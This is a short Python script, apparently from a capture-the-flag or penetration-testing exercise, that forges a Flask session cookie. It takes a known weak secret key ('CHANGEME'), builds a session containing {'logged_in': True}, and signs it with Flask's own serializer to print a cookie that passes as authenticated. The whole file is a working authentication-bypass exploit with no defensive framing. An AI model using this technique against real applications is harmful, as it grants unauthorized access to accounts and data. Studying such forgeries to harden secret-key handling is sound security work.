from flask.sessions import SecureCookieSessionInterface
from flask import Flask

# The weak secret key from the Flask app
SECRET_KEY = 'CHANGEME'

app = Flask(__name__)
app.config['SECRET_KEY'] = SECRET_KEY

session_data = {'logged_in': True}

# Create session interface like Flask does
session_interface = SecureCookieSessionInterface()
session_serializer = session_interface.get_signing_serializer(app)

forged_cookie = session_serializer.dumps(session_data)
print("Forged cookie:", forged_cookie)
